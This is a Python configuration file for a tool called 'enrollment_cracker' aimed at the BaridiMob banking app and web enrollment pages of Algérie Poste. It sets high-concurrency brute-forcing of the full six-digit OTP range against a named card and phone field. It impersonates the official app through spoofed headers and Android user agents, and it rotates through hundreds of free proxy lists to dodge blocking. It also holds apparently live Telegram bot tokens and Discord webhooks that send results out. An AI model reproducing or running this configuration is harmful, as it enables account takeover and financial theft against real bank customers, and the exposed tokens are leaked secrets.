# enrollment_cracker/config.py
import os

# ===== Target Settings
TARGET_URL = "https://baridimob.poste.dz"
TARGET_IP = "105.101.218.156" # Optional: Direct IP to bypass DNS blocks if needed
MOBILE_API_URL = f"{TARGET_URL}/mobilebank/service/enrollment/nextStep"
MOBILE_API_CAPABILITIES_URL = f"{TARGET_URL}/mobilebank/service/serverCapabilities"
MOBILE_API_BASE = f"{TARGET_URL}"
WEB_TARGET_URL = "https://baridiweb.poste.dz/rb/web/pages/enroll.xhtml"

# ===== MOBILE API HEADERS =====
MOBILE_HEADERS = {
    'Accept': 'application/json, application/*+json',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Spec-Revision': '29200428', # Restored working spec revision from successful logs
    'Platform': 'android',
    'Accept-Language': 'fr-FR,en-US;q=0.9',
    'Host': 'baridimob.poste.dz',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'identity',
    'X-Requested-With': 'dz.poste.baridimob', # Identify as the app
}

# Load Mobile API User Agents from file for massive variety
MOBILE_API_USER_AGENTS_FILE = os.path.join(os.path.dirname(__file__), "user_agents.txt")
MOBILE_API_USER_AGENTS = [
    # Samsung S23 / S22 / S21 / A-Series
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-S918B Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-S911B Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-S908B Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 12; SM-S901B Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 12; SM-G998B Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 11; SM-G991B Build/RP1A.200720.012)",
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-A536B Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 12; SM-A528B Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 11; SM-A515F Build/RP1A.200720.012)",
    "Dalvik/2.1.0 (Linux; U; Android 10; SM-A505F Build/QP1A.190711.020)",
    
    # Google Pixel 7 / 6 / 5
    "Dalvik/2.1.0 (Linux; U; Android 13; Pixel 7 Pro Build/TD1A.220804.031)",
    "Dalvik/2.1.0 (Linux; U; Android 13; Pixel 7 Build/TD1A.220804.031)",
    "Dalvik/2.1.0 (Linux; U; Android 12; Pixel 6 Pro Build/SD1A.210817.036)",
    "Dalvik/2.1.0 (Linux; U; Android 12; Pixel 6 Build/SD1A.210817.036)",
    "Dalvik/2.1.0 (Linux; U; Android 11; Pixel 5 Build/RQ3A.211001.001)",
    
    # Xiaomi / Redmi / POCO
    "Dalvik/2.1.0 (Linux; U; Android 12; 2201116SG Build/SKQ1.211006.001)",
    "Dalvik/2.1.0 (Linux; U; Android 11; M2012K11AG Build/RKQ1.200826.002)",
    "Dalvik/2.1.0 (Linux; U; Android 10; Redmi Note 9 Pro Build/QKQ1.200512.002)",
    "Dalvik/2.1.0 (Linux; U; Android 11; M2102J20SG Build/RKQ1.201112.002)",
    "Dalvik/2.1.0 (Linux; U; Android 12; 22041216G Build/SKQ1.211006.001)",
    
    # Oppo / Realme / Vivo
    "Dalvik/2.1.0 (Linux; U; Android 12; CPH2357 Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 11; CPH2127 Build/RP1A.200720.011)",
    "Dalvik/2.1.0 (Linux; U; Android 12; RMX3393 Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 11; RMX3085 Build/RP1A.200720.011)",
    "Dalvik/2.1.0 (Linux; U; Android 12; V2144 Build/SP1A.210812.016)",
    
    # Huawei (Older but common)
    "Dalvik/2.1.0 (Linux; U; Android 10; ELS-NX9 Build/HUAWEIELS-NX9)",
    "Dalvik/2.1.0 (Linux; U; Android 10; VOG-L29 Build/HUAWEIVOG-L29)",
    "Dalvik/2.1.0 (Linux; U; Android 9; LYA-L29 Build/HUAWEILYA-L29)",
    
    # Generic / Emulator / Others
    "Dalvik/2.1.0 (Linux; U; Android 9; BVL-AN16 Build/PQ3A.190705.09121607)",
    "Dalvik/2.1.0 (Linux; U; Android 11; SM-G991B Build/RP1A.200720.012)",
    "Dalvik/2.1.0 (Linux; U; Android 12; SM-G973F Build/SP1A.210812.016)",
    "Dalvik/2.1.0 (Linux; U; Android 13; SM-A525F Build/TP1A.220624.014)",
    "Dalvik/2.1.0 (Linux; U; Android 10; SM-G960F Build/QP1A.190711.020)",
]

if os.path.exists(MOBILE_API_USER_AGENTS_FILE):
    with open(MOBILE_API_USER_AGENTS_FILE, "r", encoding="utf-8") as f:
        extra_uas = [line.strip() for line in f if line.strip()]
        if extra_uas:
            MOBILE_API_USER_AGENTS = extra_uas

# ===== Concurrency Settings
CONCURRENCY = 300            # Increased for maximum attack speed
MAX_CONNECTIONS = 3000        # Safety cap to avoid WinError 10055
TIMEOUT = 5                   # Aggressive rotation
MAX_RETRIES = 5

# Logging
VERBOSE = False  # Set to False for maximum performance
SHOW_COUNTRY_INFO = True
PROCESSES = os.cpu_count() or 4

# ===== PROXY SETTINGS =====
WORKING_PROXIES_FILE = "workingproxys.txt"
DEAD_PROXIES_FILE = "deadproxies.txt"
BLACKLISTED_PROXIES_FILE = "blacklistedproxies.txt"
MIN_WORKING_PROXIES = 5       # Start attack after this many verified (Highly optimized)
SOURCE_BAN_THRESHOLD = 0.30     # Ban source if 30% proxies are dead
SOURCE_BAN_DURATION = 86400      # Ban duration in seconds (24 hours)
PROXY_REFRESH_INTERVAL = 300   # Re-fetch every 5 minutes
PROXY_CHECK_TIMEOUT = 10         # Timeout for proxy verification
SOURCE_STATS_FILE = os.path.join("logs", "source_stats.json")

# Jump-start proxies (Direct IPs) to bypass total DNS failure
JUMP_START_PROXIES = [
    "http://185.199.108.133:443", # GitHub IP
    "http://149.154.167.220:443", # Telegram IP
    "http://162.159.138.232:443", # Discord IP
]

# ===== OTP CRACKER CONFIG =====
OTP_TARGET_PHONE = "0700 000000"
OTP_TARGET_CARD = "6280703000000000"
OTP_TARGET_EXPIRY = "12/26" 
OTP_CONCURRENCY = 1000
OTP_RANGE_START = 0
OTP_RANGE_END = 999999

# ===== NOTIFICATION CREDENTIALS (fill in later) =====
TELEGRAM_BOTS = [
    {"token": "7959759209:AAE7FpLaMDBK7SSoW9esH03-11FW9Fc2elE", "chat_id": "7718954347"},
    {"token": "7959759209:AAE7FpLaMDBK7SSoW9esH03-11FW9Fc2elE", "chat_id": "8412982045"},
]
DISCORD_WEBHOOKS = [
    "https://discord.com/api/webhooks/1467527996486320168/v2mQLo1uP9fIkz4pm2hgKWIZBSmec31ysYyMPN6cMyfTWeCmTcbjRF-gH7j-f5oDcigD",
    "https://discord.com/api/webhooks/1470947905014599702/wNwn99Q4eCHcTpYd8HtSMlKMeqWcI7VeqPgfTQDDjd4vxVxqnvCkvGfHmlumuCslTXpZ",
]

# ===== 250+ PROXY SOURCES =====

HTTP_PROXY_SOURCES = [
    # === Dynamic API Sources (Massive Global Lists) ===
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=https",
    "https://spys.me/proxy.txt",
    
    # === GitHub Raw Lists ===
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/Monosearch/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/cnfree.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
    "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-Repo/master/proxy_list.txt",
    "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
    "https://raw.githubusercontent.com/aslisk/proxyhttps/main/https.txt",
    "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/ObcbO/getproxy/master/http.txt",
    "https://raw.githubusercontent.com/ErcinDedeworker/proxy/main/http.txt",
    "https://raw.githubusercontent.com/casals-ar/proxy-list/main/http",
    "https://raw.githubusercontent.com/FLAVIOSAMUELVN/Proxy-List/main/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-https.txt",
    "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
    "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/http.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/http.txt",
    "https://raw.githubusercontent.com/casals-ar/proxy-list/main/https",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/http.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/https.txt",
    "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
    
    # === Country Specific (DZ, FR, TN, MA, ES) ===
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/DZ.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/FR.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/TN.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/MA.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/ES.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/http.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/https.txt",
    "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/https.txt",
    "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/https.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/https.txt",
    "https://raw.githubusercontent.com/SevenworksDev/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/SevenworksDev/proxy-list/main/proxies/https.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
    "https://raw.githubusercontent.com/andigwandi/free-proxy/main/proxy_list.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/http.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/http.txt",
    "https://raw.githubusercontent.com/casals-ar/proxy-list/main/https",
    "https://raw.githubusercontent.com/mahdibland/V2RayAggregator/master/EternityAirConfig/http.txt",
    "https://raw.githubusercontent.com/PawDro/Proxy-List/main/http.txt",
    "https://raw.githubusercontent.com/PawDro/Proxy-List/main/https.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/https.txt",
    "https://raw.githubusercontent.com/s54a/PROXY-LIST/master/http.txt",
    "https://raw.githubusercontent.com/s54a/PROXY-LIST/master/https.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-list/master/proxies/http.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-list/master/proxies/https.txt",
    "https://raw.githubusercontent.com/tt-shokan/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/tt-shokan/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/MrLittleX/Proxy-List/main/http.txt",
    "https://raw.githubusercontent.com/MrLittleX/Proxy-List/main/https.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/http.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/https.txt",
    "https://raw.githubusercontent.com/ObcbO/getproxy/master/https.txt",
    "https://raw.githubusercontent.com/rx443/proxy-list/main/online/http.txt",
    "https://raw.githubusercontent.com/rx443/proxy-list/main/online/https.txt",
    "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/free.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/https.txt",
    "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/http.txt",
    "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/http.txt",
    "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/https.txt",
    "https://raw.githubusercontent.com/berkay-digital/Proxy-Starter/main/http.txt",
    "https://raw.githubusercontent.com/yuceltoluyag/GoodProxy/main/raw.txt",
    "https://raw.githubusercontent.com/NotUnko/autoproxies/main/http.txt",
    "https://raw.githubusercontent.com/mhdirnjbr/Free-Proxy/main/http.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/http.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/https.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/http.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/http.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/https.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/http.txt",
    "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt",
    "https://raw.githubusercontent.com/andigwandi/free-proxy/main/proxy_list.txt",
    "https://raw.githubusercontent.com/MrMarble/proxy-list/main/all.txt",
    "https://raw.githubusercontent.com/r00tee/Proxy-List/main/Https.txt",
    "https://raw.githubusercontent.com/a]eladawy/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/https.txt",
    "https://raw.githubusercontent.com/User-R3X/proxy-list/main/online/http.txt",
    "https://raw.githubusercontent.com/User-R3X/proxy-list/main/online/https.txt",
    "https://raw.githubusercontent.com/Flavnory1/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
    "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/FLAVOR-4/proxy-list/main/HTTP.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/http_proxies.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/roma8ok/proxy-list/main/proxy-list-http.txt",
    # === API Endpoints ===
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=yes",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=https",
    "https://api.openproxylist.xyz/http.txt",
    "https://proxylist.geonode.com/api/proxy-list?limit=500&page=1&sort_by=lastChecked&sort_type=desc&protocols=http%2Chttps",
    "https://proxylist.geonode.com/api/proxy-list?limit=500&page=2&sort_by=lastChecked&sort_type=desc&protocols=http%2Chttps",
    "https://proxylist.geonode.com/api/proxy-list?limit=500&page=3&sort_by=lastChecked&sort_type=desc&protocols=http%2Chttps",
    "https://multiproxy.org/txt_all/proxy.txt",
    "https://raw.githubusercontent.com/proxy-nova/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/proxy-nova/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/elliottophellia/proxylist/master/results/http/global/http_len.txt",
    "https://raw.githubusercontent.com/elliottophellia/proxylist/master/results/https/global/https_len.txt",
    "https://raw.githubusercontent.com/Flavnory1/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/Flavnory1/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/calidog/certstream-proxy/main/http.txt",
    "https://raw.githubusercontent.com/dpangestuw/Free-Proxy/main/http_proxy.txt",
    "https://raw.githubusercontent.com/dpangestuw/Free-Proxy/main/https_proxy.txt",
]

SOCKS4_PROXY_SOURCES = [
    # === Dynamic API Sources ===
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=10000&country=all",
    "https://www.proxy-list.download/api/v1/get?type=socks4",
    
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
    "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks4.txt",
    "https://raw.githubusercontent.com/ErcinDedeworker/proxy/main/socks4.txt",
    "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks4",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
    "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks4.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks4.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/socks4.txt",
    "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks4.txt",
    "https://raw.githubusercontent.com/mhdirnjbr/Free-Proxy/main/socks4.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/socks4.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/socks4.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks4.txt",
    "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/socks4.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks4.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS4.txt",
    "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/NotUnko/autoproxies/main/socks4.txt",
    "https://raw.githubusercontent.com/berkay-digital/Proxy-Starter/main/socks4.txt",
    "https://raw.githubusercontent.com/roma8ok/proxy-list/main/proxy-list-socks4.txt",
    "https://raw.githubusercontent.com/elliottophellia/proxylist/master/results/socks4/global/socks4_len.txt",
    "https://raw.githubusercontent.com/dpangestuw/Free-Proxy/main/socks4_proxy.txt",
    "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/socks4.txt",
    "https://raw.githubusercontent.com/proxy-nova/proxy-list/main/socks4.txt",
    # API
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=5000&country=all",
    "https://www.proxy-list.download/api/v1/get?type=socks4",
    "https://api.openproxylist.xyz/socks4.txt",
]

SOCKS5_PROXY_SOURCES = [
    # === Dynamic API Sources ===
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all",
    "https://www.proxy-list.download/api/v1/get?type=socks5",
    
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks5/data.txt",
    
    # === Country Specific (DZ, FR, TN, MA, ES) ===
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/DZ.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/FR.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/TN.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/MA.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/country/ES.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks5.txt",
    "https://raw.githubusercontent.com/ErcinDedeworker/proxy/main/socks5.txt",
    "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks5",
    "https://raw.githubusercontent.com/FLAVIOSAMUELVN/Proxy-List/main/socks5.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
    "https://raw.githubusercontent.com/manuGMG/proxy-365/main/SOCKS5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks5.txt",
    "https://raw.githubusercontent.com/SevenworksDev/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks5.txt",
    "https://raw.githubusercontent.com/mahdibland/V2RayAggregator/master/EternityAirConfig/socks5.txt",
    "https://raw.githubusercontent.com/PawDro/Proxy-List/main/socks5.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/s54a/PROXY-LIST/master/socks5.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-list/master/proxies/socks5.txt",
    "https://raw.githubusercontent.com/tt-shokan/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/MrLittleX/Proxy-List/main/socks5.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/socks5.txt",
    "https://raw.githubusercontent.com/rx443/proxy-list/main/online/socks5.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/socks5.txt",
    "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks5.txt",
    "https://raw.githubusercontent.com/mhdirnjbr/Free-Proxy/main/socks5.txt",
    "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/socks5.txt",
    "https://raw.githubusercontent.com/im-razvan/proxy_list/main/socks5.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks5.txt",
    "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/socks5.txt",
    "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks5.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS5.txt",
    "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/NotUnko/autoproxies/main/socks5.txt",
    "https://raw.githubusercontent.com/berkay-digital/Proxy-Starter/main/socks5.txt",
    "https://raw.githubusercontent.com/roma8ok/proxy-list/main/proxy-list-socks5.txt",
    "https://raw.githubusercontent.com/elliottophellia/proxylist/master/results/socks5/global/socks5_len.txt",
    "https://raw.githubusercontent.com/dpangestuw/Free-Proxy/main/socks5_proxy.txt",
    "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/socks5.txt",
    "https://raw.githubusercontent.com/proxy-nova/proxy-list/main/socks5.txt",
    # API
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=5000&country=all",
    "https://www.proxy-list.download/api/v1/get?type=socks5",
    "https://api.openproxylist.xyz/socks5.txt",
]

PROXY_SOURCES = HTTP_PROXY_SOURCES + SOCKS4_PROXY_SOURCES + SOCKS5_PROXY_SOURCES

# ===== USER AGENTS =====
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
]

# ===== MULTI-SESSION CONFIG =====
SESSIONS_PER_WORKER = 50
SESSION_ROTATION_INTERVAL = 200
